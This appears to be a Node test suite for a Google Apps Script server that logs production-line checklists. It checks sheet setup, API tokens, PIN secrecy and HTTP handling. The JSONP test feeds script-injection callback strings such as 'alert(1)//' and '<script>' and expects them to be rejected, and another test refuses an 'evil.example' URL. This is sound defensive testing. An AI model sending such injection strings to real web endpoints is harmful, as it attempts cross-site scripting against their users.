/* Тести сервера Apps Script (apps-script/Server.gs) над імітацією сервісів GAS (tools/gas-mock.mjs).
 * Core.gs (= assets/core.js) і Server.gs виконуються як у Apps Script: звичайні скрипти
 * в одному vm-контексті зі спільною глобальною областю.
 * Запуск: cd lines && node --test tests/server.test.mjs
 * Час «зараз» — 25.09.2026 06:00Z = 09:00 за Києвом (UTC+3). */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { createGasMock, loadGasProject } from '../tools/gas-mock.mjs';
import { REF_DEMO, refDemoSheets, startDevServer } from '../tools/dev-server.mjs';
import LinesCore from './load-core.mjs';

const { SCHEMA, TABLES, LABELS } = LinesCore;
const NOW = '2026-09-25T06:00:00Z';
const MIN = 60e3, HOUR = 3600e3, DAY = 86400e3;
const J = (x) => JSON.parse(JSON.stringify(x));          // обʼєкти з vm-контексту → звичайні
const SERVER_SRC = readFileSync(fileURLToPath(new URL('../apps-script/Server.gs', import.meta.url)), 'utf8');

/* ------------------------------------------------------------------ фікстури */

function project(opts = {}) {
  const { ctx: G, inspect: I } = loadGasProject({ now: NOW, ...opts });
  const P = {
    G, I,
    get token() { return I.properties().API_TOKEN; },
    get pin() { return I.properties().ADMIN_PIN; },
    iso: (ms = 0) => new Date(I.clock.now().getTime() + ms).toISOString(),
    advance: (ms) => I.clock.advance(ms),
    post(req) {
      const out = G.doPost({ postData: { contents: JSON.stringify(req), type: 'text/plain' }, parameter: {} });
      assert.equal(out.getMimeType(), 'application/json');
      return JSON.parse(out.getContent());
    },
    call: (action, params = {}, device = 'Планшет лінії 1') => P.post({ action, token: P.token, device, ...params }),
    admin: (action, params = {}) => P.post({ action, token: P.token, device: 'Кабінет керівника', admin: P.pin, ...params }),
    ok(r) { assert.equal(r.ok, true, 'очікувався ok: ' + JSON.stringify(r).slice(0, 600)); return r; },
    save(table, row) { return P.ok(P.admin('save', { table, row })).row; },
    sheet: (table) => I.sheet(SCHEMA[table].sheet),
    rows: (table) => I.sheet(SCHEMA[table].sheet).records(),              // ключі — заголовки аркуша
    row: (table, id) => P.rows(table).find((r) => r.ID === id || r['Параметр'] === id),
    store: () => new G.SheetStore()
  };
  return P;
}
function ready(opts) {
  const P = project(opts);
  P.G.setup();
  return P;
}
function configure(P) {
  P.save('lines', { id: 'L1', name: 'Лінія фасування №1', kind: 'Фасувальна' });
  P.save('items', { id: 'I1', line_id: 'L1', occasions: 'start', section: 'Огляд', text: 'Огородження справні', type: 'check', critical: true });
  P.save('items', { id: 'I2', line_id: 'L1', occasions: 'start', section: 'Параметри', text: 'Тиск повітря, бар', type: 'number', unit_label: 'бар', min: 5.5, max: 7 });
  P.save('items', { id: 'I3', line_id: 'L1', occasions: 'end', section: 'Миття', text: 'Лінію промито', type: 'check' });
  P.save('meters', { id: 'M1', line_id: 'L1', name: 'Вироблено, шт', unit_label: 'шт', mode: 'inc', ask_on_end: true });
  P.save('rules', { id: 'R1', line_id: 'L1', title: 'ТО-1 фасувального автомата', work_type: 'to', interval_days: 30 });
  P.save('staff', { id: 'S1', name: 'Олена Коваленко', role: 'operator', line_ids: 'L1' });
}
const START_OK = [{ item_id: 'I1', value: 'ok' }, { item_id: 'I2', value: '6,2' }];
function wrongPin(pin, i) { return String((Number(pin) + i + 1) % 1e6).padStart(6, '0'); }

/* ------------------------------------------------------------------ довідник персоналу (усі люди вигадані) */

const REF = REF_DEMO;
const refPerson = (id) => REF.people.find((x) => x.id === id);
const REF_PINS = REF.people.filter((x) => x.pin).map((x) => x.pin);
const isDateV = (v) => Object.prototype.toString.call(v) === '[object Date]';
const setting = (P, key) => { const r = P.row('settings', key); return r ? r['Значення'] : undefined; };
/* вигаданий довідник у mock-таблицях проєкту (ще не підключений) */
function addRef(P, o = {}) {
  return P.I.addSpreadsheet({ id: o.id || REF.id, name: 'Довідник персоналу (тест)', sheets: o.sheets || refDemoSheets(o.people, o.positions) });
}
/* проєкт після setup із підключеним довідником (settings_save з аварійним PIN власника) */
function refReady(opts) {
  const P = ready(opts);
  P.ref = addRef(P);
  P.sync = P.ok(P.admin('settings_save', { values: { staff_source: REF.url } })).staff_sync;
  // лист «Довідник персоналу підключено» (його перевіряє окремий тест) — убік, щоб тести рахували лише свої листи
  P.connectMails = P.I.mails.splice(0);
  return P;
}
/* змінити людей вигаданого довідника: patch = {emp_id: {поле: значення}}, add — нові люди, remove — прибрати рядки */
function editRef(P, patch = {}, add = [], remove = []) {
  const cur = P.people || REF.people.map((x) => ({ ...x }));
  P.people = cur.filter((x) => !remove.includes(x.id)).map((x) => (patch[x.id] ? { ...x, ...patch[x.id] } : x)).concat(add);
  const v = refDemoSheets(P.people, P.positions || REF.positions);
  for (const n of Object.keys(v)) P.ref.setSheet(n, v[n]);
}
const login = (P, id, pin, device) => P.call('login', pin === undefined ? { staff_id: id } : { staff_id: id, pin }, device);
const tokenOf = (P, id, device) => P.ok(login(P, id, refPerson(id).pin, device)).token;
// вхід у «Керівництво» — окремий запит (scope: 'admin'): лише його токен дає права керівника
const adminLogin = (P, id, pin, device) => P.call('login', pin === undefined ? { staff_id: id, scope: 'admin' } : { staff_id: id, pin, scope: 'admin' }, device);
const adminTokenOf = (P, id, device) => P.ok(adminLogin(P, id, refPerson(id).pin, device)).token;
/* запит з особистим токеном (без аварійного PIN) */
const as = (P, tok, action, params = {}, device = 'Планшет майстра') => P.post({ action, token: P.token, device, op_token: tok, ...params });
const staffCells = (P) => JSON.stringify(P.sheet('staff').values());
/* PIN як окреме число в тексті (не частина довшого числа) */
/* лічильник невдалих спроб у кеші: скільки, початок вікна, відбиток останньої спроби; у «довгих» лічильниках — ще й
   відбитки вже врахованих невірних PIN (16 шістнадцяткових символів кожен) */
const CACHE_VALUE_RE = /^\{"n":\d+,"t":\d+,"last":"[0-9a-f]{0,16}"(,"m":\["[0-9a-f]{16}"(,"[0-9a-f]{16}")*\])?\}$/;
const pinInText = (text, pin) => new RegExp('(^|\\D)' + pin + '(\\D|$)').test(text);
const isProse = (s) => /[^\x00-\x7F]|\s/.test(s);
/* усі ключі та прості значення всередині відповіді. Лічильники «підтвердження особи» у звітах ({pin: 3, none: 1, …} —
   скільки записів зроблено з PIN) — це кількість, а не PIN: їхній ключ «pin» записуємо окремо */
const AUTH_KEYS = Object.keys(LABELS.auth).sort().join();
function deep(x, acc = { keys: new Set(), vals: [] }) {
  if (Array.isArray(x)) x.forEach((v) => deep(v, acc));
  else if (x && typeof x === 'object') {
    const counters = Object.keys(x).sort().join() === AUTH_KEYS && Object.values(x).every((v) => typeof v === 'number');
    for (const [k, v] of Object.entries(x)) { acc.keys.add(counters && k === 'pin' ? 'pin (лічильник)' : k); deep(v, acc); }
  } else if (x !== null && x !== undefined) acc.vals.push(String(x));
  return acc;
}
const pinHashes = (P) => { const ST = P.sheet('staff'), c = ST.col('PIN (хеш)'); return c ? ST.values().slice(1).map((r) => r[c - 1]).filter(Boolean) : []; };
/* у відповіді / тексті немає: хешів PIN, самих PIN, «чутливих» значень довідника, секрету підпису */
function assertNoSecrets(P, text, what, pins = REF_PINS) {
  const secret = P.I.properties().AUTH_SECRET;
  assert.ok(!REF.sentinel.test(text), what + ': «чутливе» значення довідника');
  if (secret) assert.ok(!text.includes(secret), what + ': секрет підпису');
  for (const h of pinHashes(P)) assert.ok(!text.includes(h), what + ': хеш PIN');
  for (const pin of pins) assert.ok(!pinInText(text, pin), what + ': PIN ' + pin);
}
function assertClean(P, res, what, pins = REF_PINS) {
  const d = deep(res), secret = P.I.properties().AUTH_SECRET, hashes = pinHashes(P);
  for (const k of ['pin', 'pin_hash', '_ref', 'secret', 'AUTH_SECRET']) assert.ok(!d.keys.has(k), what + ': ключ ' + k);
  for (const v of d.vals) {
    assert.ok(!REF.sentinel.test(v), what + ': «чутливе» значення довідника');
    assert.ok(!secret || !v.includes(secret), what + ': секрет підпису');
    assert.ok(!hashes.some((h) => v.includes(h)), what + ': хеш PIN');
    for (const pin of pins) {
      assert.notEqual(v.trim(), pin, what + ': PIN');
      if (isProse(v)) assert.ok(!pinInText(v, pin), what + ': PIN у тексті «' + v.slice(0, 80) + '»');
    }
  }
  return d;
}
/* кожна клітинка таблиці застосунку: без PIN, без «чутливих» значень, без секрету; хеші PIN — лише в «PIN (хеш)» */
function assertCellsClean(P, pins = REF_PINS) {
  const secret = P.I.properties().AUTH_SECRET, staffSheet = SCHEMA.staff.sheet;
  const hc = P.sheet('staff').col('PIN (хеш)'), hashes = pinHashes(P);
  let cells = 0;
  for (const name of P.I.sheetNames()) {
    P.I.sheet(name).values().forEach((row, ri) => row.forEach((v, ci) => {
      if (v === '' || v === null || v === undefined) return;
      cells++;
      const s = isDateV(v) ? v.toISOString() : String(v), at = name + '!R' + (ri + 1) + 'C' + (ci + 1);
      assert.ok(!REF.sentinel.test(s), at + ': «чутливе» значення довідника');
      assert.ok(!s.includes(secret), at + ': секрет підпису');
      if (name === staffSheet && ci + 1 === hc && ri > 0) { assert.match(s, /^[0-9a-f]{64}$/, at); return; }
      assert.ok(!hashes.some((h) => s.includes(h)), at + ': хеш PIN поза стовпцем «PIN (хеш)»');
      for (const pin of pins) {
        assert.notEqual(s.trim(), pin, at + ': PIN');
        if (isProse(s)) assert.ok(!pinInText(s, pin), at + ': PIN у тексті');
      }
    }));
  }
  return { cells, hashes };
}

/* ================================================================== gas-mock */

describe('gas-mock: семантика Apps Script', () => {
  test('діапазони, розміри, порожній аркуш, невідомі методи', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const ss = g.SpreadsheetApp.getActiveSpreadsheet();
    const sh = ss.insertSheet('Тест', 1);
    assert.equal(sh.getLastRow(), 0);
    assert.equal(sh.getLastColumn(), 0);
    assert.throws(() => sh.getRange(1, 1, 0, 1), /at least 1/);
    assert.throws(() => sh.getRange(1, 1, 1, 0), /at least 1/);
    assert.throws(() => sh.getRange(0, 1), /too small/);
    assert.throws(() => sh.getRange(1000, 1, 2, 1), /outside the dimensions/);
    assert.throws(() => sh.getRange(1, 1, 2, 2).setValues([[1, 2]]), /number of rows/);
    assert.throws(() => sh.getRange(1, 1, 1, 2).setValues([[1]]), /number of columns/);
    assert.deepEqual(sh.getRange(1, 1, 1, 2).getValues(), [['', '']]);
    assert.throws(() => sh.appendRow(['x']), /not implemented in mock/);
    assert.throws(() => g.SpreadsheetApp.getActiveSheet(), /not implemented in mock/);
    assert.throws(() => g.SpreadsheetApp.getUi(), /Cannot call SpreadsheetApp.getUi\(\)/);
    sh.insertRowsAfter(1000, 5);
    assert.equal(sh.getMaxRows(), 1005);
    assert.equal(I.sheetNames().join('|'), 'Аркуш1|Тест');
  });

  test('введення як у Sheets: формули, апостроф, числа, дати, логічні', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const sh = g.SpreadsheetApp.getActiveSpreadsheet().getSheets()[0];
    const d = new Date('2026-09-25T10:00:00Z');
    sh.getRange(1, 1, 1, 12).setValues([['=1+1', '\'=1+1', '007', '5,5', '-3', '25.09.2026', '2026-09-25 08:30', '12:30', 'TRUE', d, true, '- пункт']]);
    const v = sh.getRange(1, 1, 1, 12).getValues()[0];
    assert.equal(v[0], '#ERROR!');
    assert.equal(v[1], '=1+1');
    assert.equal(v[2], 7);
    assert.equal(v[3], 5.5);
    assert.equal(v[4], -3);
    assert.equal(v[5].toISOString(), '2026-09-24T21:00:00.000Z');       // північ за Києвом
    assert.equal(v[6].toISOString(), '2026-09-25T05:30:00.000Z');
    assert.ok(v[7] instanceof Date);
    assert.equal(v[8], true);
    assert.equal(v[9].getTime(), d.getTime());
    assert.equal(v[10], true);
    assert.equal(v[11], '#ERROR!');
    assert.deepEqual(I.formulas.map((f) => f.formula), ['=1+1', '=- пункт']);
    assert.equal(sh.getRange(1, 1, 1, 2).getFormulas()[0][0], '=1+1');
    assert.equal(sh.getRange(1, 1, 1, 2).getFormulas()[0][1], '');
    // прапорець робить порожні клітинки FALSE
    sh.getRange(3, 1, 2, 1).setDataValidation(g.SpreadsheetApp.newDataValidation().requireCheckbox().build());
    assert.equal(sh.getLastRow(), 4);
  });

  test('дата-час — «настінний» час поясу таблиці: зміна поясу зсуває записані моменти (як у Sheets)', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const ss = g.SpreadsheetApp.getActiveSpreadsheet(), sh = ss.getSheets()[0];
    const d = new Date('2026-09-25T04:25:00Z');                          // 07:25 за Києвом
    sh.getRange(1, 1, 1, 2).setValues([[d, '25.09.2026 07:25']]);
    assert.deepEqual(sh.getRange(1, 1, 1, 2).getValues()[0].map((x) => x.toISOString()), [d.toISOString(), d.toISOString()]);
    ss.setSpreadsheetTimeZone('Europe/Warsaw');                          // 07:25 тепер — за Варшавою
    assert.deepEqual(sh.getRange(1, 1, 1, 2).getValues()[0].map((x) => x.toISOString()), ['2026-09-25T05:25:00.000Z', '2026-09-25T05:25:00.000Z']);
    assert.equal(I.sheet('Аркуш1').cell(1, 1).toISOString(), '2026-09-25T05:25:00.000Z');
  });

  test('формат «Звичайний текст» (@): рядок — буквально; ліміт клітинок; create / deleteColumns', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW, cellLimit: 60000 });
    const ss = g.SpreadsheetApp.getActiveSpreadsheet(), sh = ss.getSheets()[0];
    sh.getRange(2, 1, 10, 1).setNumberFormat('@');
    sh.getRange(2, 1, 1, 2).setValues([['0427', '0427']]);
    sh.getRange(3, 1).setValue('=1+1');
    sh.getRange(4, 1).setValue('\'0042');
    I.sheet('Аркуш1').type(5, 1, '007');
    assert.deepEqual(sh.getRange(2, 1, 4, 1).getValues().map((r) => r[0]), ['0427', '=1+1', '\'0042', '007']);
    assert.equal(sh.getRange(2, 2).getValue(), 427, 'без формату — число');
    assert.deepEqual(I.formulas, []);
    // ліміт: 1000×26 = 26 000 на аркуш
    ss.insertSheet('Другий');
    assert.equal(I.spreadsheet.cells(), 52000);
    assert.throws(() => ss.insertSheet('Третій'), /above the limit of 60000 cells/);
    assert.throws(() => sh.insertRowsAfter(1000, 400), /above the limit/);
    sh.deleteColumns(9, 18);
    assert.equal(sh.getMaxColumns(), 8);
    assert.throws(() => sh.deleteColumns(1, 8), /all the columns/);
    assert.equal(I.spreadsheet.cells(), 34000);
    sh.insertRowsAfter(1000, 400);
    const nb = g.SpreadsheetApp.create('Архів', 10, 3);
    assert.equal(nb.getSheets()[0].getMaxColumns(), 3);
    assert.equal(I.spreadsheets()[0].name, 'Архів');
    assert.equal(g.SpreadsheetApp.openById(nb.getId()).getName(), 'Архів');
  });

  test('Utilities, Cache, Lock, тригери, годинник', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const U = g.Utilities;
    assert.equal(U.formatDate(new Date('2026-03-29T00:30:00Z'), 'Europe/Kyiv', 'yyyy-MM-dd HH:mm Z'), '2026-03-29 02:30 +0200');
    assert.equal(U.formatDate(new Date('2026-03-29T01:30:00Z'), 'Europe/Kyiv', 'yyyy-MM-dd HH:mm Z'), '2026-03-29 04:30 +0300');
    assert.equal(U.formatDate(new Date('2026-09-25T06:00:00Z'), 'Mars/Base', 'HH:mm Z'), '06:00 +0000');    // як у Java: GMT
    assert.equal(U.parseDate('2026-10-25 00:00:00', 'Europe/Kyiv', 'yyyy-MM-dd HH:mm:ss').toISOString(), '2026-10-24T21:00:00.000Z');
    assert.throws(() => U.formatDate(new Date(), 'UTC', 'yyyy QQ'), /not implemented in mock/);
    assert.match(U.getUuid(), /^[0-9a-f-]{36}$/);
    const c = g.CacheService.getScriptCache();
    c.put('k', 'v', 60);
    assert.equal(c.get('k'), 'v');
    I.clock.advance(61e3);
    assert.equal(c.get('k'), null);
    const lock = g.LockService.getScriptLock();
    I.lock.hold();
    assert.equal(lock.tryLock(1000), false);
    assert.throws(() => lock.waitLock(1000), /Lock timeout/);
    I.lock.release();
    assert.equal(lock.tryLock(1000), true);
    assert.equal(I.lock.held(), true);
    lock.releaseLock();
    assert.equal(I.lock.held(), false);
    assert.throws(() => g.ScriptApp.newTrigger('f').timeBased().atHour(7).create(), /exactly one schedule/);
    assert.throws(() => g.ScriptApp.newTrigger('f').timeBased().everyHours(3), /one of 1, 2, 4/);
    g.ScriptApp.newTrigger('f').timeBased().atHour(7).everyDays(1).inTimezone('Europe/Kyiv').create();
    assert.equal(I.triggers()[0].atHour, 7);
    assert.equal(new g.Date().toISOString(), new Date(Date.parse(NOW) + 61e3).toISOString());
    assert.equal(g.Date.now(), Date.parse(NOW) + 61e3);
  });
});

/* ================================================================== setup */

describe('setup()', () => {
  test('аркуші в порядку TABLES, заголовки, оформлення, налаштування, секрети, тригери', () => {
    const P = project({ spreadsheetTz: 'America/New_York' });
    const r = J(P.G.setup());
    assert.equal(r.ok, true);
    const names = TABLES.map((t) => SCHEMA[t].sheet);
    assert.deepEqual(P.I.sheetNames(), names, 'порожній «Аркуш1» видалено, решта — у порядку TABLES');
    assert.equal(r.removed_sheet, 'Аркуш1');
    for (const t of TABLES) {
      const sh = P.sheet(t);
      assert.deepEqual(sh.header(), SCHEMA[t].cols.map((c) => c.t), t);
      assert.equal(sh.frozenRows, 1, t);
      assert.equal(sh.styleAt(1, 1, 'fontWeight'), 'bold', t);
      SCHEMA[t].cols.forEach((c, i) => {
        const col = i + 1;
        if (c.service) {
          assert.equal(sh.styleAt(1, col, 'background'), '#d9d9d9', t + '.' + c.k);
          assert.match(sh.noteAt(1, col), /Службовий стовпець/);
        }
        if (c.base === 'date') assert.match(sh.formatAt(2, col), /^dd\.MM\.yyyy/, t + '.' + c.k);
        if (c.base === 'enum') {
          const v = sh.validationAt(5, col);
          assert.equal(v.type, 'VALUE_IN_LIST', t + '.' + c.k);
          assert.deepEqual(v.values, Object.values(LABELS[c.set]));
          assert.equal(v.allowInvalid, true);
        }
      });
    }
    assert.equal(P.sheet('events').noteAt(1, 1).includes('анулюйте'), true);
    // PIN: на планшети не передається ні він, ні хеш; хеш PIN із довідника — окремий службовий стовпець
    const stf = P.sheet('staff');
    assert.match(stf.noteAt(1, stf.col('PIN')), /Звичайний текст/);
    assert.match(stf.noteAt(1, stf.col('PIN')), /на планшети він не передається/);
    assert.doesNotMatch(stf.noteAt(1, stf.col('PIN')), /передається лише його хеш/);
    assert.match(stf.noteAt(1, stf.col('PIN (хеш)')), /ключований хеш PIN/);
    assert.equal(stf.styleAt(1, stf.col('PIN (хеш)'), 'background'), '#d9d9d9');
    assert.equal(stf.formatAt(2, stf.col('PIN (хеш)')), '@');
    assert.equal(stf.noteAt(1, stf.col('ID')) || '', '', 'ручний режим — без примітки про довідник');
    // налаштування: усі несервісні ключі + sheet_url, з описом (службові staff_synced_at / staff_sync_note зʼявляються
    // після першої синхронізації з довідником)
    const st = P.rows('settings');
    const keys = st.map((x) => x['Параметр']);
    assert.deepEqual(keys, [...LinesCore.SETTINGS_META.filter((m) => !m.service).map((m) => m.key), 'sheet_url']);
    assert.ok(keys.includes('staff_source') && keys.includes('roles_admin') && keys.includes('pin_policy'));
    assert.equal(P.row('settings', 'staff_source')['Значення'], '', 'довідник не підключено — ручний режим');
    assert.ok(st.every((x) => x['Опис']));
    assert.equal(P.row('settings', 'digest_hour')['Значення'], '7', 'число як текст (апостроф)');
    assert.equal(P.row('settings', 'instant_due')['Значення'], 'так');
    assert.equal(P.row('settings', 'sheet_url')['Значення'], P.I.spreadsheet.url);
    // секрети
    assert.match(P.token, /^[A-Za-z0-9]{24}$/);
    assert.match(P.pin, /^\d{6}$/);
    // тригери
    const tr = P.I.triggers();
    assert.equal(tr.length, 2);
    const daily = tr.find((x) => x.handler === 'dailyJob'), hourly = tr.find((x) => x.handler === 'hourlyJob');
    assert.equal(daily.atHour, 7);
    assert.equal(daily.everyDays, 1);
    assert.equal(daily.tz, 'Europe/Kyiv');
    assert.equal(hourly.everyHours, 1);
    assert.equal(P.I.spreadsheet.timeZone(), 'Europe/Kyiv');
    // без UI — повідомлення в журнал виконання, а не виняток
    assert.ok(P.I.logs.some((l) => /Готово/.test(l.text)));
  });

  test('повторний запуск — ідемпотентний; правки в таблиці зберігаються', () => {
    const P = ready();
    const token = P.token, pin = P.pin;
    const S = P.sheet('settings');
    S.type(2, S.col('Значення'), 'ТОВ «Смак»');            // company
    S.raw(4, S.col('Опис'), '');                           // опис manager_emails стерто
    const r = J(P.G.setup());
    assert.deepEqual(r.created, []);
    assert.equal(r.settings_added, 0);
    assert.deepEqual(r.generated, []);
    assert.equal(P.token, token);
    assert.equal(P.pin, pin);
    assert.equal(P.I.triggers().length, 2);
    assert.equal(P.rows('settings').length, LinesCore.SETTINGS_META.filter((m) => !m.service).length + 1);
    assert.equal(r.roles_copied, 0);
    assert.equal(r.staff_sync, null);
    assert.equal(P.row('settings', 'company')['Значення'], 'ТОВ «Смак»');
    assert.ok(P.rows('settings')[2]['Опис'], 'порожній опис доповнено');
    TABLES.forEach((t) => assert.equal(P.sheet(t).header().length, SCHEMA[t].cols.length, t));
  });

  test('сітка аркушів — під ширину схеми; порожні стовпці старих аркушів прибирає повторний setup', () => {
    const P = ready();
    for (const t of TABLES) assert.equal(P.sheet(t).maxColumns, SCHEMA[t].cols.length, t);
    const total = TABLES.reduce((n, t) => n + P.sheet(t).maxRows * P.sheet(t).maxColumns, 0);
    assert.equal(P.I.spreadsheet.cells(), total);
    // аркуш зі старої версії (26 стовпців) і власний стовпець керівника з даними
    const L = P.sheet('lines'), w = SCHEMA.lines.cols.length;
    P.store().sheet_('lines').insertColumnsAfter(w, 11);
    L.type(1, w + 2, 'Коментар керівника');
    L.type(2, w + 2, 'перевірити датчик');
    assert.equal(L.maxColumns, w + 11);
    P.G.setup();
    assert.equal(L.maxColumns, w + 2, 'порожні стовпці праворуч видалено, стовпець із даними лишився');
    assert.equal(L.cell(2, w + 2), 'перевірити датчик');
  });

  test('повідомлення setup: наступні кроки — адреса /exec і manager_emails (доки не задані)', () => {
    const P = project({ ui: true });
    let r = J(P.G.setup());
    assert.match(r.message, /Вказати адресу веб-застосунку \(\/exec\)/);
    assert.match(r.message, /manager_emails/);
    assert.match(r.message, /листи-нагадування не надсилаються/);
    assert.match(r.message, /Показати токен і PIN/);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    P.I.ui.reply('https://script.google.com/macros/s/AKfycbx1/exec');
    P.G.setApiUrl();
    r = J(P.G.setup());
    assert.doesNotMatch(r.message, /manager_emails/);
    assert.doesNotMatch(r.message, /Вказати адресу/);
    assert.equal(r.cells, P.I.spreadsheet.cells());
    // інструкція в заголовку Server.gs: екран «неперевірений застосунок», Code.gs, manager_emails
    assert.match(SERVER_SRC, /Google не перевірив цей застосунок/);
    assert.match(SERVER_SRC, /«Додатково» \(Advanced\) → «Перейти до/);
    assert.match(SERVER_SRC, /«Code\.gs»/);
    assert.match(SERVER_SRC, /«manager_emails»/);
  });

  test('меню onOpen і повідомлення в UI', () => {
    const P = project({ ui: true });
    P.G.onOpen({});
    const m = P.I.ui.menus[0];
    assert.equal(m.caption, 'Облік ліній');
    const items = m.items.filter((x) => !x.separator);
    assert.deepEqual(items.map((x) => x.caption), ['Початкове налаштування', 'Заповнити демо-даними',
      'Підключити довідник персоналу', 'Оновити персонал з довідника', 'Зняти паузи входу', 'Ключ контролера (датчики ліній)', 'Надіслати звіт зараз',
      'Перевірити строки ТО зараз', 'Оновити «План ППР»', 'Перерахувати мотогодини', 'Архівувати старі чек-листи',
      'Вказати адресу веб-застосунку (/exec)', 'Показати токен і PIN']);
    assert.deepEqual(items.filter((x) => /довідник/.test(x.caption)).map((x) => x.fn), ['connectStaffRef', 'syncStaffNow']);
    items.forEach((x) => assert.equal(typeof P.G[x.fn], 'function', x.fn));
    P.G.setup();
    assert.equal(P.I.ui.alerts[0].title, 'Початкове налаштування');
    const s = J(P.G.showSecrets());
    assert.equal(s.token, P.token);
    assert.ok(P.I.ui.alerts[1].prompt.includes(P.token) && P.I.ui.alerts[1].prompt.includes(P.pin));
    // з меню getUrl() дає тестову …/dev — її не показуємо як адресу API; пояснюємо, де взяти …/exec
    assert.equal(s.url, '');
    assert.ok(!P.I.ui.alerts[1].prompt.includes('MOCK_HEAD_DEPLOYMENT'), 'адресу …/dev не показано');
    assert.match(P.I.ui.alerts[1].prompt, /\/dev, — тестова/);
    assert.match(P.I.ui.alerts[1].prompt, /Вказати адресу веб-застосунку/);
    // власник вставляє …/exec (з пробілами й параметрами — обрізаються)
    const exec = 'https://script.google.com/macros/s/AKfycbxREAL_deploy-1/exec';
    P.I.ui.reply('  ' + exec + '?x=1 ');
    let u = J(P.G.setApiUrl());
    assert.equal(u.ok, true);
    assert.equal(P.I.properties().API_URL, exec);
    assert.equal(P.I.ui.prompts.at(-1).buttons, 'OK_CANCEL');
    const s2 = J(P.G.showSecrets());
    assert.equal(s2.url, exec);
    assert.ok(P.I.ui.alerts.at(-1).prompt.includes(exec));
    // …/dev, чужа адреса, «Скасувати» — не зберігаються
    P.I.ui.reply('https://script.google.com/macros/s/AKfycbxHEAD/dev');
    u = J(P.G.setApiUrl());
    assert.equal(u.ok, false);
    assert.match(u.message, /тестова адреса \(\/dev\)/);
    P.I.ui.reply('https://evil.example/macros/s/x/exec');
    assert.equal(J(P.G.setApiUrl()).ok, false);
    P.I.ui.reply(exec.replace('REAL', 'OTHER'), 'CANCEL');
    assert.equal(J(P.G.setApiUrl()).cancelled, true);
    assert.equal(P.I.properties().API_URL, exec);
    // Google Workspace: …/a/macros/<домен>/s/<id>/exec
    const ws = 'https://script.google.com/a/macros/foodline.ua/s/AKfycbxWS/exec';
    assert.equal(J(P.G.setApiUrl(ws)).ok, true);
    assert.equal(P.I.properties().API_URL, ws);
  });

  test('getService().getUrl(): …/exec лише у веб-запиті; така адреса — і в «Показати токен і PIN»', () => {
    const P = ready();
    assert.match(P.G.ScriptApp.getService().getUrl(), /\/dev$/, 'поза doGet/doPost — …/dev');
    assert.match(P.I.webRequest(() => P.G.ScriptApp.getService().getUrl()), /\/exec$/);
    assert.equal(J(P.G.showSecrets()).url, '');
    assert.equal(J(P.I.webRequest(() => P.G.showSecrets())).url, 'https://script.google.com/macros/s/MOCK_DEPLOYMENT/exec');
  });

  test('onOpen без UI не кидає; showSecrets до налаштування', () => {
    const P = project();
    P.G.onOpen({});
    const s = J(P.G.showSecrets());
    assert.equal(s.ok, false);
    assert.match(s.message, /Початкове налаштування/);
  });
});

/* ================================================================== HTTP */

describe('HTTP: doGet / doPost, токен', () => {
  test('ping без токена — лише {ok, version}; з токеном — повна відповідь', () => {
    const P = ready();
    assert.deepEqual(P.post({ action: 'ping' }), { ok: true, version: LinesCore.VERSION });
    assert.deepEqual(P.post({ action: 'ping', token: 'wrong' }), { ok: true, version: LinesCore.VERSION });
    const r = P.ok(P.call('ping'));
    assert.equal(r.company, 'Foodline Production');
    assert.equal(r.server, '1.3.0');
    assert.equal(LinesCore.VERSION, '1.3.0');
    assert.equal(r.now, new Date(NOW).toISOString());
  });

  test('BAD_TOKEN: без токена, невірний, токен не налаштовано', () => {
    const P = ready();
    assert.equal(P.post({ action: 'bootstrap' }).error, 'BAD_TOKEN');
    assert.equal(P.post({ action: 'bootstrap', token: P.token + 'x' }).error, 'BAD_TOKEN');
    assert.equal(P.post({ action: 'event', token: ' ' }).error, 'BAD_TOKEN');
    assert.equal(P.post({ action: 'bootstrap', token: P.token }).ok, true);
    const Q = project();
    const r = Q.post({ action: 'bootstrap', token: '' });
    assert.equal(r.error, 'BAD_TOKEN');
    assert.equal(r.message, LinesCore.ERR_MSG.BAD_TOKEN);
  });

  test('без Core.gs — зрозуміла помилка JSON, а не виняток', () => {
    const { ctx } = loadGasProject({ now: NOW, files: [{ source: SERVER_SRC, name: 'Server.gs' }] });
    const r = JSON.parse(ctx.doPost({ postData: { contents: '{"action":"ping"}' }, parameter: {} }).getContent());
    assert.equal(r.error, 'SERVER_ERROR');
    assert.match(r.message, /Core\.gs/);
  });

  test('doPost: невірний JSON → BAD_REQUEST; параметри URL доповнюють тіло', () => {
    const P = ready();
    const bad = JSON.parse(P.G.doPost({ postData: { contents: '{oops' }, parameter: {} }).getContent());
    assert.equal(bad.error, 'BAD_REQUEST');
    const r = JSON.parse(P.G.doPost({ postData: { contents: JSON.stringify({ token: P.token }) }, parameter: { action: 'ping' } }).getContent());
    assert.equal(r.company, 'Foodline Production');
  });

  test('doGet: JSON, payload, JSONP з перевіркою callback; запис через JSONP (резервний канал клієнта)', () => {
    const P = ready();
    configure(P);
    const g = P.G.doGet({ parameter: { action: 'bootstrap', token: P.token } });
    assert.equal(g.getMimeType(), 'application/json');
    assert.deepEqual(JSON.parse(g.getContent()).lines.map((l) => l.id), ['L1']);
    const h = JSON.parse(P.G.doGet({ parameter: { action: 'history', token: P.token, payload: JSON.stringify({ types: ['checks'], limit: 5 }) } }).getContent());
    assert.equal(h.ok, true);
    assert.deepEqual(h.events, []);
    const j = P.G.doGet({ parameter: { action: 'ping', token: P.token, callback: 'fl_cb$1' } });
    assert.equal(j.getMimeType(), 'application/javascript');
    const m = /^\/\*\*\/fl_cb\$1\((.*)\);$/s.exec(j.getContent());
    assert.ok(m, j.getContent());
    assert.equal(JSON.parse(m[1]).ok, true);
    for (const cb of ['alert(1)//', 'a.b', '1abc', 'x'.repeat(65), '<script>']) {
      const bad = P.G.doGet({ parameter: { action: 'ping', callback: cb } });
      assert.equal(bad.getMimeType(), 'application/json', cb);
      assert.ok(!bad.getContent().includes(cb), 'callback не повертається: ' + cb);
      assert.equal(JSON.parse(bad.getContent()).error, 'BAD_REQUEST');
    }
    const badPayload = JSON.parse(P.G.doGet({ parameter: { action: 'bootstrap', token: P.token, payload: '[1' } }).getContent());
    assert.equal(badPayload.error, 'BAD_REQUEST');
